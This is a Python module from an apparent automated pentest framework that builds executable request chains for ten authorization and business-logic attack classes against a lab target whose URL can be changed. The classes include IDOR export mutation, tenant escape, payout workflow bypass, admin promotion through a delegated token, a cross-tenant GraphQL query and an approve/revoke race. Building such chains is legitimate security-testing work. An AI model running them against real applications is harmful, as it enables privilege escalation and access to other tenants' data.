from __future__ import annotations

"""Explicit end-to-end bug-class playbooks for the owned lab target.

This module closes the gap between "the brain saw a surface" and "the hands
have a concrete, executable chain".  It is deliberately not a broad scanner:
it emits a bounded playbook for each supported bug class with concrete HTTP/WS
steps, non-empty bodies for state-changing requests, readback requirements and
strict confirmation requirements.
"""

import json
import os
import re
import time
from dataclasses import asdict, dataclass, field
from pathlib import Path
from typing import Any
from urllib.parse import urljoin, urlparse

from alisx.core.env_policy import env_target_url, lab_max_power_enabled
from alisx.core.execution_artifacts import classify_executable
from alisx.core.execution_contract import stamp_contract
from alisx.core.loader import load_dir

SAFE_METHODS = {"GET", "HEAD", "OPTIONS"}
ACTIVE_METHODS = {"POST", "PUT", "PATCH", "DELETE"}
TEN_BUG_CLASSES = (
    "idor_bola",
    "tenant_escape",
    "workflow_bypass",
    "state_transition_abuse",
    "role_permission_bypass",
    "graphql_authorization",
    "excessive_data_exposure",
    "session_auth_logic",
    "race_timing",
    "websocket_realtime_auth",
)

ID_RE = re.compile(r"(?<![A-Za-z0-9_])([0-9]{1,8}|[A-Za-z]+:[0-9]+|[a-fA-F0-9]{8,32})(?![A-Za-z0-9_])")


def _base() -> str:
    base = (env_target_url() or os.getenv("ALISX_TARGET_URL") or "http://127.0.0.1:8000").strip()
    return base.rstrip("/")


def _url(path: str) -> str:
    if path.startswith(("http://", "https://", "ws://", "wss://")):
        return path
    return _base() + "/" + path.lstrip("/")


def _ws_url(path: str = "/ws") -> str:
    base = _base()
    p = urlparse(base)
    scheme = "wss" if p.scheme == "https" else "ws"
    host = p.netloc or "127.0.0.1:8000"
    return f"{scheme}://{host}{path}"


def _read_json(path: Path, default: Any) -> Any:
    try:
        return json.loads(path.read_text(encoding="utf-8"))
    except Exception:
        return default


def _write_json(path: Path, data: Any) -> None:
    path.write_text(json.dumps(data, indent=2, ensure_ascii=False, default=str), encoding="utf-8")


def _blob(value: Any, limit: int = 40000) -> str:
    try:
        return json.dumps(value, ensure_ascii=False, default=str)[:limit]
    except Exception:
        return str(value)[:limit]


def _body_of(row: dict[str, Any]) -> Any:
    for key in ("body", "json", "payload", "data", "graphql"):
        if row.get(key) not in (None, "", {}, []):
            return row.get(key)
    req = row.get("request") if isinstance(row.get("request"), dict) else {}
    for key in ("body", "json", "payload", "data", "graphql"):
        if req.get(key) not in (None, "", {}, []):
            return req.get(key)
    return None


def _headers_of(row: dict[str, Any]) -> dict[str, str]:
    for key in ("headers", "request_headers"):
        if isinstance(row.get(key), dict) and row.get(key):
            return {str(k): str(v) for k, v in row[key].items() if v is not None}
    req = row.get("request") if isinstance(row.get("request"), dict) else {}
    for key in ("headers", "request_headers"):
        if isinstance(req.get(key), dict) and req.get(key):
            return {str(k): str(v) for k, v in req[key].items() if v is not None}
    return {}


def _method_of(row: dict[str, Any]) -> str:
    return str(row.get("method") or (row.get("request") or {}).get("method") or "GET").upper()


def _url_of(row: dict[str, Any]) -> str:
    raw = str(row.get("url") or row.get("endpoint") or (row.get("request") or {}).get("url") or "")
    if raw.startswith("/"):
        return _url(raw)
    return raw


def _role_of(row: dict[str, Any]) -> str:
    return str(row.get("role") or row.get("capture_role") or (row.get("request") or {}).get("role") or "attacker")


@dataclass
class WireSeed:
    method: str
    url: str
    role: str
    headers: dict[str, str] = field(default_factory=dict)
    body: Any = None


@dataclass
class BugClassStep:
    step_id: str
    bug_class: str
    chain_index: int
    method: str
    target_url: str
    role: str
    mode: str
    objective: str
    payload: Any = None
    headers: dict[str, str] = field(default_factory=dict)
    expected: str = "deny_or_sanitize_or_state_diff"
    readback: list[dict[str, Any]] = field(default_factory=list)
    proof_contract: dict[str, Any] = field(default_factory=dict)
    source: str = "bug_class_playbook"
    module: str = "BugClassPlaybook"
    hand_id: str = "bug_class_playbook"
    family: str = "business_logic"
    priority: int = 100
    risk: str = "guarded"
    meta: dict[str, Any] = field(default_factory=dict)

    def to_task(self) -> dict[str, Any]:
        data = asdict(self)
        data["endpoint"] = self.target_url
        data["url"] = self.target_url
        is_ws = self.target_url.startswith(("ws://", "wss://"))
        data["executable_request"] = {
            "method": self.method,
            "url": self.target_url,
            "headers": self.headers or {"X-ALIS-Source": "bug_class_playbook"},
            "body": self.payload if is_ws else (None if self.method in SAFE_METHODS else self.payload),
            "role": self.role,
            "source": self.source,
        }
        data["request"] = dict(data["executable_request"])
        data["body"] = self.payload if is_ws else (None if self.method in SAFE_METHODS else self.payload)
        data["payload"] = self.payload if is_ws else (None if self.method in SAFE_METHODS else self.payload)
        data["readback_plan"] = self.readback
        data["artifact_kind"] = "executable_request"
        data["verification_stage"] = "READY_TO_EXECUTE"
        data["mode"] = self.mode
        return stamp_contract(data, source_module="bug_class_playbook")


@dataclass
class BugClassPlaybook:
    bug_class: str
    title: str
    surface: list[str]
    steps: list[BugClassStep]
    readiness: str
    missing: list[str] = field(default_factory=list)


@dataclass
class BugClassPlaybookResult:
    generated_at: float
    max_power: bool
    class_count: int
    task_count: int
    ready_classes: int
    playbooks: list[dict[str, Any]]
    tasks: list[dict[str, Any]]
    coverage: dict[str, dict[str, Any]]


def _wire_seeds(input_dir: Path) -> list[WireSeed]:
    seeds: list[WireSeed] = []
    for row in load_dir(input_dir):
        if not isinstance(row, dict):
            continue
        url = _url_of(row)
        if not url:
            continue
        seeds.append(WireSeed(_method_of(row), url, _role_of(row), _headers_of(row), _body_of(row)))
    return seeds


def _find_seed(seeds: list[WireSeed], contains: str, *, method: str | None = None) -> WireSeed | None:
    needle = contains.lower()
    for s in seeds:
        if needle in s.url.lower() and (method is None or s.method.upper() == method.upper()):
            return s
    return None


def _id_from_seeds(seeds: list[WireSeed], contains: str, default: str = "1") -> str:
    seed = _find_seed(seeds, contains)
    if seed:
        blob = seed.url + " " + _blob(seed.body)
        ids = [m.group(1) for m in ID_RE.finditer(blob)]
        numeric = [x for x in ids if x.isdigit()]
        if numeric:
            return numeric[0]
        if ids:
            return ids[0]
    return default


def _headers(seed: WireSeed | None) -> dict[str, str]:
    headers = dict(seed.headers if seed else {})
    headers.setdefault("Content-Type", "application/json")
    headers.setdefault("X-ALIS-Source", "bug_class_playbook")
    return headers


def _body(seed: WireSeed | None, fallback: Any) -> Any:
    if seed and seed.body not in (None, "", {}, []):
        return seed.body
    return fallback


def _readback(method: str, path: str, role: str = "attacker", body: Any = None) -> dict[str, Any]:
    return {"method": method, "url": _url(path), "role": role, "body": body}


def _step(bug_class: str, idx: int, method: str, path: str, objective: str, *, role: str = "attacker", body: Any = None, headers: dict[str, str] | None = None, readback: list[dict[str, Any]] | None = None, priority: int = 100, mode: str | None = None, meta: dict[str, Any] | None = None) -> BugClassStep:
    method = method.upper()
    return BugClassStep(
        step_id=f"{bug_class}_{idx:02d}", bug_class=bug_class, chain_index=idx, method=method, target_url=_url(path) if not path.startswith(("ws://", "wss://")) else path,
        role=role, mode=mode or ("auto_safe" if method in SAFE_METHODS else "max_power_execute_to_impact"), objective=objective,
        payload=None if method in SAFE_METHODS else body, headers=headers or {"Content-Type": "application/json", "X-ALIS-Source": "bug_class_playbook"},
        readback=readback or [], family=bug_class, hand_id=f"{bug_class}_end_to_end", priority=priority,
        proof_contract={
            "bug_class": bug_class,
            "requires": ["live_execution", "readback", "attacker_victim_or_state_comparison"],
            "confirmed_if": "live execution plus readback proves unauthorized state/object/role/tenant impact",
            "protected_if": "server denies, sanitizes, or state/readback remains unchanged",
        },
        meta={"end_to_end_playbook": True, "class_playbook": bug_class, **(meta or {})},
    )


def build_playbooks(input_dir: str | Path = "data/input") -> list[BugClassPlaybook]:
    seeds = _wire_seeds(Path(input_dir))
    export_id = _id_from_seeds(seeds, "/api/exports/", "1")
    invoice_id = _id_from_seeds(seeds, "/api/invoices/", "1")
    payout_id = _id_from_seeds(seeds, "/api/payouts/", "1")
    access_id = _id_from_seeds(seeds, "/api/access-requests/", "1")
    pending_id = _id_from_seeds(seeds, "/api/auth/pending/", "1")
    project_own = os.getenv("ALISX_PLAYBOOK_OWN_PROJECT_ID", "Project:4")
    project_foreign = os.getenv("ALISX_PLAYBOOK_FOREIGN_PROJECT_ID", "Project:1")
    alias = os.getenv("ALISX_PLAYBOOK_TENANT_ALIAS", "vc-prod-shadow")
    ws_topic = os.getenv("ALISX_PLAYBOOK_WS_TOPIC", "payroll-q4-v2")

    created: list[BugClassPlaybook] = []

    def add(cls: str, title: str, surfaces: list[str], steps: list[BugClassStep]) -> None:
        ready = all(classify_executable(s.to_task()).executable for s in steps)
        missing = [s.step_id for s in steps if not classify_executable(s.to_task()).executable]
        created.append(BugClassPlaybook(cls, title, surfaces, steps, "EXECUTABLE" if ready else "PARTIAL", missing))

    export_seed = _find_seed(seeds, "/api/exports", method="POST")
    add("idor_bola", "IDOR/BOLA export ledger mutate-target finalize", ["/billing", "/api/exports*"], [
        _step("idor_bola", 1, "POST", "/api/exports", "Create export candidate", body=_body(export_seed, {"ledger_id": "1", "format": "json"}), headers=_headers(export_seed), readback=[_readback("GET", f"/api/exports/{export_id}/preview")]),
        _step("idor_bola", 2, "GET", f"/api/exports/{export_id}/preview", "Baseline sparse preview", readback=[_readback("GET", "/billing")]),
        _step("idor_bola", 3, "POST", f"/api/exports/{export_id}/mutate-target", "Mutate target ledger to foreign candidate", body={"target_ledger_id": "ALISX_FOREIGN_OBJECT_REF", "sparse": True}, readback=[_readback("GET", f"/api/exports/{export_id}/preview"), _readback("GET", "/billing")]),
        _step("idor_bola", 4, "POST", f"/api/exports/{export_id}/finalize", "Finalize mutated export and verify readback", body={"confirm": True}, readback=[_readback("GET", f"/api/exports/{export_id}/preview")]),
    ])

    add("tenant_escape", "Workspace switch + invite preview + shadow tenant settings", ["/invites", "/api/workspace/switch", "/api/shadow/tenant-settings"], [
        _step("tenant_escape", 1, "POST", "/api/workspace/switch", "Switch or mirror workspace context", body={"alias": alias, "workspace_alias": alias}, readback=[_readback("GET", "/invites")]),
        _step("tenant_escape", 2, "POST", "/api/invite/preview", "Preview invite for shadow tenant alias", body={"alias": alias, "tenant_alias": alias}, readback=[_readback("GET", f"/api/shadow/tenant-settings?alias={alias}")]),
        _step("tenant_escape", 3, "GET", f"/api/shadow/tenant-settings?alias={alias}", "Readback shadow tenant settings after switch/preview", readback=[_readback("GET", "/invites")]),
    ])

    payout_seed = _find_seed(seeds, "/api/payouts", method="POST")
    add("workflow_bypass", "Mobile payout draft attestation gap", ["/payouts", "/m/api/payouts/*"], [
        _step("workflow_bypass", 1, "POST", "/api/payouts", "Create payout candidate", body=_body(payout_seed, {"amount": 100, "currency": "USD", "destination": "lab-beneficiary"}), headers=_headers(payout_seed), readback=[_readback("GET", "/payouts")]),
        _step("workflow_bypass", 2, "POST", f"/api/payouts/{payout_id}/profile", "Attach payout profile", body={"profile_complete": True, "attestation": False}, readback=[_readback("GET", "/payouts")]),
        _step("workflow_bypass", 3, "POST", f"/m/api/payouts/{payout_id}/draft", "Mobile draft without attestation", body={"draft": True, "mobile": True, "attestation": "missing"}, readback=[_readback("GET", "/payouts")]),
        _step("workflow_bypass", 4, "POST", f"/api/payouts/{payout_id}/review-note", "Manual review note to bridge workflow", body={"note": "manual-review", "state": "review"}, readback=[_readback("GET", "/approvals")]),
        _step("workflow_bypass", 5, "POST", f"/api/payouts/{payout_id}/submit", "Submit payout after mobile draft", body={"submit": True}, readback=[_readback("GET", "/approvals")]),
        _step("workflow_bypass", 6, "POST", f"/api/payouts/{payout_id}/manager-approve", "Manager approve after bypassed draft", body={"approve": True}, readback=[_readback("GET", "/payouts"), _readback("GET", "/approvals")]),
    ])

    invoice_seed = _find_seed(seeds, "/api/invoices", method="POST")
    add("state_transition_abuse", "Invoice forbidden transition chain", ["/billing", "/api/invoices/*"], [
        _step("state_transition_abuse", 1, "POST", "/api/invoices", "Create invoice", body=_body(invoice_seed, {"amount": 100, "currency": "USD", "status": "draft"}), headers=_headers(invoice_seed), readback=[_readback("GET", f"/api/invoices/{invoice_id}/debug-preview")]),
        *[_step("state_transition_abuse", i+2, "POST", f"/api/invoices/{invoice_id}/transition", f"Transition invoice to {state}", body={"transition": state, "target_state": state}, readback=[_readback("GET", f"/api/invoices/{invoice_id}/debug-preview"), _readback("GET", "/billing")]) for i, state in enumerate(["review", "cancel", "pay", "refund", "reopen"])],
    ])

    add("role_permission_bypass", "Task token preference validation to admin promote", ["/api-tokens", "/api/admin/promote"], [
        _step("role_permission_bypass", 1, "POST", "/api/tasks/delegate", "Create/delegate task token", body={"scope": "admin.promote", "target_role": "admin", "delegate": True}, readback=[_readback("GET", "/api-tokens")]),
        _step("role_permission_bypass", 2, "POST", "/api/preferences/notifications", "Validate task token via notification preference", body={"task_token": "ALISX_TASK_TOKEN", "notifications": True}, readback=[_readback("GET", "/settings")]),
        _step("role_permission_bypass", 3, "POST", "/api/admin/promote", "Promote using delegated token", body={"task_token": "ALISX_TASK_TOKEN", "target_user_id": "ALISX_FOREIGN_OBJECT_REF", "role": "admin"}, readback=[_readback("GET", "/admin"), _readback("GET", "/team")]),
    ])

    gql_body = {
        "operationName": "SecretNodeBatch",
        "query": "query SecretNodeBatch($ids:[ID!]!, $includeArchived:Boolean!){ nodes(ids:$ids){ id ... on Project { id name ownerId archived secret(includeArchived:$includeArchived) } } }",
        "variables": {"ids": [project_own, project_foreign], "includeArchived": True},
    }
    add("graphql_authorization", "GraphQL mixed own/foreign node authorization", ["/graphql-playground", "/graphql"], [
        _step("graphql_authorization", 1, "POST", "/graphql", "Run mixed own/foreign SecretNodeBatch", body=gql_body, readback=[_readback("POST", "/graphql", body=gql_body)]),
    ])

    add("excessive_data_exposure", "Directory sparse mobile debug nested fields", ["/team", "/api/directory"], [
        _step("excessive_data_exposure", 1, "GET", "/api/client-manifest", "Baseline manifest for debug/mobile hints", readback=[_readback("GET", "/team")]),
        _step("excessive_data_exposure", 2, "GET", "/api/directory?fields=sparse&expand=debug&mobile=1", "Read sparse mobile debug directory", readback=[_readback("GET", "/api/directory?fields=sparse&expand=debug&mobile=1", role="victim")]),
    ])

    add("session_auth_logic", "Remember refresh tenant verification mixup", ["/settings", "/api/auth/*"], [
        _step("session_auth_logic", 1, "POST", "/api/auth/email-change/start", "Start email change", body={"email": "alisx-lab-change@example.com"}, readback=[_readback("GET", "/settings")]),
        _step("session_auth_logic", 2, "POST", "/api/auth/remember-refresh", "Refresh remember session", body={"remember": True}, readback=[_readback("GET", "/settings")]),
        _step("session_auth_logic", 3, "POST", "/api/workspace/switch", "Switch tenant before pending verification", body={"alias": alias}, readback=[_readback("GET", f"/api/auth/pending/{pending_id}")]),
        _step("session_auth_logic", 4, "GET", f"/api/auth/pending/{pending_id}", "Read pending email-change state", readback=[_readback("GET", "/settings")]),
        _step("session_auth_logic", 5, "POST", "/api/auth/email-change/verify", "Verify pending email in switched tenant context", body={"pending_id": pending_id, "code": "000000"}, readback=[_readback("GET", "/settings")]),
    ])

    add("race_timing", "Approve/revoke ghost grant with same nonce", ["/approvals", "/api/access-requests/*"], [
        _step("race_timing", 1, "POST", "/api/access-requests", "Create access request", body={"resource": "project", "scope": "write", "nonce": "ALISX_RACE_NONCE"}, readback=[_readback("GET", "/approvals")]),
        _step("race_timing", 2, "POST", f"/api/access-requests/{access_id}/approve", "Race approve branch", body={"nonce": "ALISX_RACE_NONCE", "approve": True}, readback=[_readback("GET", "/approvals")], meta={"race_group": "approve_revoke_ghost_grant"}),
        _step("race_timing", 3, "POST", f"/api/access-requests/{access_id}/revoke", "Race revoke branch", body={"nonce": "ALISX_RACE_NONCE", "revoke": True}, readback=[_readback("GET", "/approvals")], meta={"race_group": "approve_revoke_ghost_grant"}),
    ])

    ws_payload = {"type": "subscribe", "topic": ws_topic, "alias": ws_topic, "tenant_context": alias}
    add("websocket_realtime_auth", "Stale socket cross-tenant subscription", ["/realtime", "/ws"], [
        _step("websocket_realtime_auth", 1, "GET", "/realtime", "Open realtime surface before WS subscribe", readback=[_readback("GET", "/realtime")]),
        _step("websocket_realtime_auth", 2, "POST", "/api/workspace/switch", "Switch tenant while stale socket context exists", body={"alias": alias}, readback=[_readback("GET", "/realtime")]),
        _step("websocket_realtime_auth", 3, "GET", _ws_url("/ws"), "Subscribe stale websocket to cross-tenant topic", body=ws_payload, mode="max_power_execute_to_impact", readback=[{"method": "WS", "url": _ws_url("/ws"), "role": "attacker", "body": ws_payload}], meta={"websocket": True, "subscribe_payload": ws_payload}),
    ])
    return created


def run_bug_class_playbooks(input_dir: str | Path = "data/input", reports_dir: str | Path = "data/reports", proofs_dir: str | Path = "data/proofs", top: int = 300) -> dict[str, Any]:
    reports = Path(reports_dir); proofs = Path(proofs_dir)
    reports.mkdir(parents=True, exist_ok=True); proofs.mkdir(parents=True, exist_ok=True)
    playbooks = build_playbooks(input_dir)
    tasks: list[dict[str, Any]] = []
    coverage: dict[str, dict[str, Any]] = {}
    for pb in playbooks:
        pb_tasks = [s.to_task() for s in pb.steps]
        tasks.extend(pb_tasks)
        coverage[pb.bug_class] = {
            "title": pb.title,
            "readiness": pb.readiness,
            "step_count": len(pb.steps),
            "executable_steps": sum(1 for t in pb_tasks if classify_executable(t).executable),
            "missing": list(pb.missing),
            "surface": list(pb.surface),
        }
    tasks = tasks[:top]
    result = BugClassPlaybookResult(time.time(), lab_max_power_enabled(), len(playbooks), len(tasks), sum(1 for pb in playbooks if pb.readiness == "EXECUTABLE"), [asdict(pb) for pb in playbooks], tasks, coverage)
    payload = asdict(result)
    _write_json(reports / "BUG_CLASS_PLAYBOOKS.json", payload)
    _write_json(reports / "BUG_CLASS_EXECUTION_TASKS.json", {"tasks": tasks, "coverage": coverage})
    lines = ["# ALIS X — Bug Class Playbooks", "", "Explicit end-to-end execution chains for the 10 supported bug classes.", "", f"- class_count: **{len(playbooks)}**", f"- task_count: **{len(tasks)}**", f"- ready_classes: **{result.ready_classes}**", "", "## Coverage"]
    for cls in TEN_BUG_CLASSES:
        row = coverage.get(cls) or {}
        lines.append(f"- `{cls}`: {row.get('readiness')} steps={row.get('step_count')} executable={row.get('executable_steps')} surface={row.get('surface')}")
    lines += ["", "## Tasks"]
    for t in tasks[:80]:
        lines.append(f"- `{t.get('bug_class')}` {t.get('method')} `{t.get('target_url')}` — {t.get('objective')}")
    text = "\n".join(lines) + "\n"
    (reports / "BUG_CLASS_PLAYBOOKS.md").write_text(text, encoding="utf-8")
    (proofs / "BUG_CLASS_PLAYBOOKS.md").write_text(text, encoding="utf-8")
    return payload
